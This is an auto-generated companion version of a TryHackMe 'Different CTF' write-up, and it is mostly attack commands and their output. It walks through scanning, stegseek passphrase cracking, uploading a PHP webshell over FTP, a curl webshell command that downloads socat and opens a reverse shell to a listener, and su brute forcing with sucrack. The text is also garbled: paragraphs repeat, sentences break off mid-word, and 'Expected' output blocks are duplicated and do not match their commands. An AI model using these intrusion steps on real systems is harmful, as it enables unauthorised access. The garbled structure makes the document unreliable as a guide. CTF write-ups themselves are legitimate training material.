# Different CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9C69AEFF30194F6F`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Different-CTF/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Different-CTF/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Different CTF room, you'll learn: Webshell upload and modifying file permission in FTP, brute forcing local user via sucrack and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe Different CTF room, you'll learn: Webshell upload and modifying file permission in FTP, brute forcing local user via sucrack and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Objective

Reproduce the documented solution for Different CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- FTP on Port 21
- HTTP on Port 80
- Question 2 - What is the name of the secret directory ?

## Tools

gobuster, curl, wget, socat, python, strings, file, steghide, john, hydra, cyberchef, ghidra, git

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened:

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:10:16(HKT)]
└> export RHOSTS={target_ip}                                    
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:11:38(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON  VERSION
21/tcp open  ftp     syn-ack vsftpd 3.0.3
80/tcp open  http    syn-ack Apache httpd 2.4.29
|_http-generator: WordPress 5.6
|_http-title: Hello World &#8211; Just another WordPress site
|_http-server-header: Apache/2.4.29 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
Service Info: Host: {target_ip}; OS: Unix

### analysis: FTP on Port 21

We can try to login as anonymous (Guess login): Nope. It doesn't allow anonymous login. That being said, we need credentials to do futher enumeration!

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:12:51(HKT)]
└> ftp $RHOSTS
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
Name ({target_ip}:siunam): anonymous
530 Permission denied.
ftp: Login failed
ftp>
```

### analysis: HTTP on Port 80

Find domain name: Found domain: adana.thm Adding that new domain to /etc/hosts: Home page: By combining rustscan's result and the home page, we can confirm that the web application is using a CMS (Content Management System) called WordPress, and it's version is 5.6. In WordPress, we can use a vulnerability scanner called wpscan: But nothing interesting. Nevermind. Let's use gobuster to enumerate hidden directories: The /announcements/ directory is NOT a default WordPress directory.

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:19:05(HKT)]
└> echo "$RHOSTS adana.thm" | sudo tee -a /etc/hosts
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:15:58(HKT)]
└> curl -s http://$RHOSTS/ | grep -iE 'https?://.*\.thm'
[...]

...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:26:22(HKT)]
└> wpscan --url http://adana.thm/
[...]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:19:28(HKT)]
└> gobuster dir -u http://adana.thm/ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -t 100
[...]
/javascript           (Status: 301) [Size: 311] [--> http://adana.thm/javascript/]
/phpmyadmin           (Status: 301) [Size: 311] [--> http://adana.thm/phpmyadmin/]
/wp-content           (Status: 301) [Size: 311] [--> http://adana.thm/wp-content/]
/wp-admin             (Status: 301) [Size: 309] [--> http://adana.thm/wp-admin/]
[...]
/announcements        (Status: 301) [Size: 314] [--> http://adana.thm/announcements/]
/server-status        (Status: 403) [Size: 274]

### analysis: Question 2 - What is the name of the secret directory ?

Answer: /announcements/ Let's check that out: In here, we see that there are 2 files: austrailian-bulldog-ant.jpg, wordlist.txt Let's wget them: wordlist.txt: austrailian-bulldog-ant.jpg: Hmm... Maybe the image itself has something hidden? Let's try to use steghide to extract that: It needs a passphrase. Since it also has a wordlist, why not using stegseek to crack it? Cracked! The extracted file is user-pass-ftp.txt! As you can see, it's base64 encoded! (The last character is =, which is a padd

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:30:43(HKT)]
└> wget http://adana.thm/announcements/wordlist.txt
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:31:01(HKT)]
└> wget http://adana.thm/announcements/austrailian-bulldog-ant.jpg
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:26:50(HKT)]
└> curl -s http://adana.thm/announcements/ | html2text
****** Index of /announcements ******
[[ICO]]       Name                        Last_modified    Size Description
===========================================================================
[[PARENTDIR]] Parent_Directory                              - 
[[IMG]]       austrailian-bulldog-ant.jpg 2021-01-11 11:51  58K 
[[TXT]]       wordlist.txt                2021-01-11 13:48 394K 
===========================================================================
     Apache/2.4.29 (Ubuntu) Server at adana.thm Port 80
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:34:13(HKT)]
└> stegseek austrailian-bulldog-ant.jpg wordlist.txt 
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "<REDACTED_FLAG>"
[i] Original filename: "user-pass-ftp.txt".
[i] Extracting to "austrailian-bulldog-ant.jpg.out".
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:34:45(HKT)]
└> mv austrailian-bulldog-ant.jpg.out user-pass-ftp.txt
...
ftp> ls -lah
229 Entering Extended Passive Mode (|||60057|)
150 Here comes the directory listing.

### analysis: Question 2 - What is the name of the secret directory ? (command 2)

Answer: /announcements/ Let's check that out: In here, we see that there are 2 files: austrailian-bulldog-ant.jpg, wordlist.txt Let's wget them: wordlist.txt: austrailian-bulldog-ant.jpg: Hmm... Maybe the image itself has something hidden? Let's try to use steghide to extract that: It needs a passphrase. Since it also has a wordlist, why not using stegseek to crack it? Cracked! The extracted file is user-pass-ftp.txt! As you can see, it's base64 encoded! (The last character is =, which is a padd

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:31:52(HKT)]
└> head wordlist.txt
123456
12345
123456789
password
iloveyou
princess
1234567
rockyou
12345678
abc123
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:26:50(HKT)]
└> curl -s http://adana.thm/announcements/ | html2text
****** Index of /announcements ******
[[ICO]]       Name                        Last_modified    Size Description
===========================================================================
[[PARENTDIR]] Parent_Directory                              - 
[[IMG]]       austrailian-bulldog-ant.jpg 2021-01-11 11:51  58K 
[[TXT]]       wordlist.txt                2021-01-11 13:48 394K 
===========================================================================
     Apache/2.4.29 (Ubuntu) Server at adana.thm Port 80
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:34:13(HKT)]
└> stegseek austrailian-bulldog-ant.jpg wordlist.txt 
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "<REDACTED_FLAG>"
[i] Original filename: "user-pass-ftp.txt".
[i] Extracting to "austrailian-bulldog-ant.jpg.out".
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:34:45(HKT)]
└> mv austrailian-bulldog-ant.jpg.out user-pass-ftp.txt
...
ftp> ls -lah
229 Entering Extended Passive Mode (|||60057|)
150 Here comes the directory listing.

### analysis: Question 2 - What is the name of the secret directory ? (command 3)

Answer: /announcements/ Let's check that out: In here, we see that there are 2 files: austrailian-bulldog-ant.jpg, wordlist.txt Let's wget them: wordlist.txt: austrailian-bulldog-ant.jpg: Hmm... Maybe the image itself has something hidden? Let's try to use steghide to extract that: It needs a passphrase. Since it also has a wordlist, why not using stegseek to crack it? Cracked! The extracted file is user-pass-ftp.txt! As you can see, it's base64 encoded! (The last character is =, which is a padd

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:32:31(HKT)]
└> steghide extract -sf austrailian-bulldog-ant.jpg
Enter passphrase:
steghide: could not extract any data with that passphrase!
```

**Expected:** ┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:26:50(HKT)]
└> curl -s http://adana.thm/announcements/ | html2text
****** Index of /announcements ******
[[ICO]]       Name                        Last_modified    Size Description
===========================================================================
[[PARENTDIR]] Parent_Directory                              - 
[[IMG]]       austrailian-bulldog-ant.jpg 2021-01-11 11:51  58K 
[[TXT]]       wordlist.txt                2021-01-11 13:48 394K 
===========================================================================
     Apache/2.4.29 (Ubuntu) Server at adana.thm Port 80
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:34:13(HKT)]
└> stegseek austrailian-bulldog-ant.jpg wordlist.txt 
StegSeek 0.6 - https://github.com/RickdeJager/StegSeek

[i] Found passphrase: "<REDACTED_FLAG>"
[i] Original filename: "user-pass-ftp.txt".
[i] Extracting to "austrailian-bulldog-ant.jpg.out".
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.30|14:34:45(HKT)]
└> mv austrailian-bulldog-ant.jpg.out user-pass-ftp.txt
...
ftp> ls -lah
229 Entering Extended Passive Mode (|||60057|)
150 Here comes the directory listing.

### exploitation: Initial Foothold

After falling into rabbit holes, I found that our uploaded PHP webshell has a weird access privilege: As you can see, it only readable and writable by UID 1001. That being said, we can chmod command to change it to world-readable/writable/executable: Now, we should able to execute our webshell code! Nice! We have code execution! Let's get a shell! I'm user www-data! Web flag:

```bash
ftp> chmod 777 webshell.php
200 SITE CHMOD command ok.
```

**Expected:** ftp> ls -lah
[...]
-rw-------    1 1001     1001           30 Jan 31 06:40 webshell.php
[...]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.31|15:25:04(HKT)]
└> curl http://subdomain.adana.thm/webshell.php --get --data-urlencode "cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.02.02|09:07:18(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444
2023/02/02 09:07:20 socat[8591] N opening character device "/dev/pts/1" for reading and writing
2023/02/02 09:07:20 socat[8591] N listening on AF=2 0.0.0.0:4444
                                                                2023/02/02 09:07:43 socat[8591] N accepting connection from AF=2 {target_ip}:56364 on AF=2 {target_ip}:4444
                                                                2023/02/02 09:07:43 socat[8591] N starting data transfer loop with FDs [5,5] and [7,7]
                                           www-data@ubuntu:/var/www/subdomain$ 
www-data@ubuntu:/var/www/subdomain$ export TERM=xterm-256color
www-data@ubuntu:/var/www/subdomain$ stty rows 22 columns 107
www-data@ubuntu:/var/www/subdomain$ whoami;hostname;id;ip a
www-data
ubuntu

### exploitation: Initial Foothold (command 2)

After falling into rabbit holes, I found that our uploaded PHP webshell has a weird access privilege: As you can see, it only readable and writable by UID 1001. That being said, we can chmod command to change it to world-readable/writable/executable: Now, we should able to execute our webshell code! Nice! We have code execution! Let's get a shell! I'm user www-data! Web flag:

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.02.02|09:07:18(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444
2023/02/02 09:07:20 socat[8591] N opening character device "/dev/pts/1" for reading and writing
2023/02/02 09:07:20 socat[8591] N listening on AF=2 0.0.0.0:4444

┌[siunam♥earth]-(/opt/static-binaries/binaries/linux/x86_64)-[2023.02.02|09:06:27(HKT)]
└> python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

**Expected:** ftp> ls -lah
[...]
-rw-------    1 1001     1001           30 Jan 31 06:40 webshell.php
[...]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.31|15:25:04(HKT)]
└> curl http://subdomain.adana.thm/webshell.php --get --data-urlencode "cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.02.02|09:07:18(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444
2023/02/02 09:07:20 socat[8591] N opening character device "/dev/pts/1" for reading and writing
2023/02/02 09:07:20 socat[8591] N listening on AF=2 0.0.0.0:4444
                                                                2023/02/02 09:07:43 socat[8591] N accepting connection from AF=2 {target_ip}:56364 on AF=2 {target_ip}:4444
                                                                2023/02/02 09:07:43 socat[8591] N starting data transfer loop with FDs [5,5] and [7,7]
                                           www-data@ubuntu:/var/www/subdomain$ 
www-data@ubuntu:/var/www/subdomain$ export TERM=xterm-256color
www-data@ubuntu:/var/www/subdomain$ stty rows 22 columns 107
www-data@ubuntu:/var/www/subdomain$ whoami;hostname;id;ip a
www-data
ubuntu

### exploitation: Initial Foothold (command 3)

After falling into rabbit holes, I found that our uploaded PHP webshell has a weird access privilege: As you can see, it only readable and writable by UID 1001. That being said, we can chmod command to change it to world-readable/writable/executable: Now, we should able to execute our webshell code! Nice! We have code execution! Let's get a shell! I'm user www-data! Web flag:

```bash
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.02.02|09:07:23(HKT)]
└> curl http://subdomain.adana.thm/webshell.php --get --data-urlencode "cmd=wget http://{target_ip}:8000/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:4444 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane"
```

**Expected:** ftp> ls -lah
[...]
-rw-------    1 1001     1001           30 Jan 31 06:40 webshell.php
[...]
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.01.31|15:25:04(HKT)]
└> curl http://subdomain.adana.thm/webshell.php --get --data-urlencode "cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
...
┌[siunam♥earth]-(~/ctf/thm/ctf/Different-CTF)-[2023.02.02|09:07:18(HKT)]
└> socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444
2023/02/02 09:07:20 socat[8591] N opening character device "/dev/pts/1" for reading and writing
2023/02/02 09:07:20 socat[8591] N listening on AF=2 0.0.0.0:4444
                                                                2023/02/02 09:07:43 socat[8591] N accepting connection from AF=2 {target_ip}:56364 on AF=2 {target_ip}:4444
                                                                2023/02/02 09:07:43 socat[8591] N starting data transfer loop with FDs [5,5] and [7,7]
                                           www-data@ubuntu:/var/www/subdomain$ 
www-data@ubuntu:/var/www/subdomain$ export TERM=xterm-256color
www-data@ubuntu:/var/www/subdomain$ stty rows 22 columns 107
www-data@ubuntu:/var/www/subdomain$ whoami;hostname;id;ip a
www-data
ubuntu

### analysis: www-data to hakanftp

Let's do some basic enumerations! System users: Found 2 system user: hakanbey, hakanftp SUID binaries: Nothing? Capability: Nothing weird. Now, since we have a FTP credentials, we can try to Switch User to hakanftp: I'm user hakanftp!

```bash
www-data@ubuntu:/var/www/subdomain$ find / -perm -4000 2>/dev/null
```

**Expected:** www-data@ubuntu:/var/www/subdomain$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
hakanbey:x:1000:1000:hakanbey:/home/hakanbey:/bin/bash
hakanftp:x:1001:1001:,,,:/var/www/subdomain:/bin/bash
...
www-data@ubuntu:/var/www/subdomain$ su hakanftp
Password: 
<REDACTED_SECRET> whoami;hostname;id;ip a
hakanftp
ubuntu
uid=1001(hakanftp) gid=1001(hakanftp) groups=1001(hakanftp)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:e0:8b:fe:8b:6d brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::e0:8bff:fefe:8b6d/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: www-data to hakanftp (command 2)

Let's do some basic enumerations! System users: Found 2 system user: hakanbey, hakanftp SUID binaries: Nothing? Capability: Nothing weird. Now, since we have a FTP credentials, we can try to Switch User to hakanftp: I'm user hakanftp!

```bash
www-data@ubuntu:/var/www/subdomain$ getcap -r / 2>/dev/null
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/gnome-keyring-daemon = cap_ipc_lock+ep
```

**Expected:** www-data@ubuntu:/var/www/subdomain$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
hakanbey:x:1000:1000:hakanbey:/home/hakanbey:/bin/bash
hakanftp:x:1001:1001:,,,:/var/www/subdomain:/bin/bash
...
www-data@ubuntu:/var/www/subdomain$ su hakanftp
Password: 
<REDACTED_SECRET> whoami;hostname;id;ip a
hakanftp
ubuntu
uid=1001(hakanftp) gid=1001(hakanftp) groups=1001(hakanftp)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:e0:8b:fe:8b:6d brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::e0:8bff:fefe:8b6d/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: hakanftp to hakanbey

Sudo permission: Nope. Listening ports: As you can see, it has some local loopback listening ports: 22, 631, 3306 Port 3306 is MySQL, we already enumerated it in PHPMyAdmin. Port 631 is Internet Printing Protocol (IPP). This port is to provide printing service. The Internet Printing Protocol (IPP) is defined in RFC2910 and RFC2911. It's an extendable protocol, for example ‘IPP Everywhere’ is a candidate for a standard in mobile and cloud printing and IPP extensions for 3D printing have been rele

```bash
hakanftp@ubuntu:~$ netstat -tunlp
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -
tcp        0      0 {target_ip}:53           0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:22            0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      -
tcp6       0      0 :::80                   :::*                    LISTEN      -
tcp6       0      0 :::21                   :::*                    LISTEN      -
tcp6       0      0 ::1:631                 :::*                    LISTEN      -
udp        0      0 {target_ip}:53           0.0.0.0:*                           -
udp        0      0 0.0.0.0:68              0.0.0.0:*                           -
udp        0      0 0.0.0.0:40524           0.0.0.0:*                           -
udp        0      0 0.0.0.0:631             0.0.0.0:*                           -
udp        0      0 0.0.0.0:5353            0.0.0.0:*                           -
udp6       0      0 :::5353                 :::*                                -
udp6       0      0 :::33043                :::*                                -
```

**Expected:** hakanftp@ubuntu:~$ sudo -l
[...]
Password: 
<REDACTED_SECRET>, user hakanftp may not run sudo on ubuntu.
...
hakanftp@ubuntu:~$ curl http://127.0.0.1:631/

  
    
    
    
    
    
    
    Home - CUPS 2.2.7
  
[...]
...
hakanftp@ubuntu:/tmp$ cd sucrack
hakanftp@ubuntu:/tmp/sucrack$ ./configure
[...]
sucrack configuration
---------------------
sucrack version		: 1.2.3
target system           : LINUX
sucrack link flags      : -pthread
sucrack compile flags	: -DSTATIC_BUFFER  -DLINUX -DSUCRACK_TITLE="\"sucrack 1.2.3 (LINUX)\""
hakanftp@ubuntu:/tmp/sucrack$ make
[...]
...
hakanftp@ubuntu:/tmp/sucrack$ /tmp/sucrack/src/sucrack -h
sucrack 1.2.3 (LINUX) - the su cracker
Copyright (C) 2006  Nico Leidecker; nfl@portcullis-security.com

 Usage: /tmp/sucrack/src/sucrack [-char] [-w num] [-b size] [-s sec] [-u user] [-l rules] wordlist
[...

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Different-CTF/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Different-CTF/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
